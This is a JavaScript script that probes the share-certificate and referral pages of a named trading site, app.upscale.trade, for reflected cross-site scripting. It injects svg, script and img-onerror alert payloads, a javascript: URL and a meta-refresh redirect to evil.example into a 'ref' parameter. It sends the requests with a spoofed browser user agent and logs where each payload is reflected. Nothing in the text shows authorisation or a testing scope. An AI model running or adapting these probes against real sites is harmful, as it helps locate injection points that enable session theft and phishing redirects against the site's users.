const UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/131.0.0.0 Safari/537.36';
const CERT='3e1aea2d-1fe5-45db-9f23-c166a890f463';
const P={
 q_svg:"'><svg/onload=alert(1)>",
 q_script:"'><script>alert(1)</script>",
 q_img:"'><img src=x onerror=alert(1)>",
 q_fakemeta:"'><meta http-equiv=refresh content='0;url=https://evil.example'>",
 jsurl:"javascript:alert(1)"
};
const probes=[];
probes.push(['cert_baseline','https://app.upscale.trade/share/certificate/'+CERT]);
for(const k in P) probes.push(['cert_'+k,'https://app.upscale.trade/share/certificate/'+CERT+'?ref='+encodeURIComponent(P[k])]);
probes.push(['ref_q_svg','https://app.upscale.trade/share/referral/TN0PK?ref='+encodeURIComponent(P.q_svg)]);
probes.push(['ref_q_script','https://app.upscale.trade/share/referral/TN0PK?ref='+encodeURIComponent(P.q_script)]);
(async()=>{
 for(const [tag,url] of probes){
  try{
   const r=await fetch(url,{headers:{'user-agent':UA},redirect:'manual'});
   const t=await r.text();
   console.log('PROBE',tag,'STATUS',r.status,'LEN',t.length);
   if(tag==='cert_baseline') console.log('FULLBODY',JSON.stringify(t));
   const key=tag.includes('script')?'<script>alert(1)':tag.includes('svg')?'<svg/onload':tag.includes('img')?'<img src=x':tag.includes('fakemeta')?'<meta http-equiv':'';
   if(key){const i=t.indexOf(key); console.log('CTX', i>=0? JSON.stringify(t.slice(Math.max(0,i-260),i+200)) : 'not-reflected');}
   if(tag==='cert_jsurl'){const i=t.indexOf('javascript:'); console.log('CTXJS', i>=0? JSON.stringify(t.slice(Math.max(0,i-200),i+150)):'none');}
  }catch(e){console.log('PROBE',tag,'ERR',String(e).slice(0,160));}
 }
})();
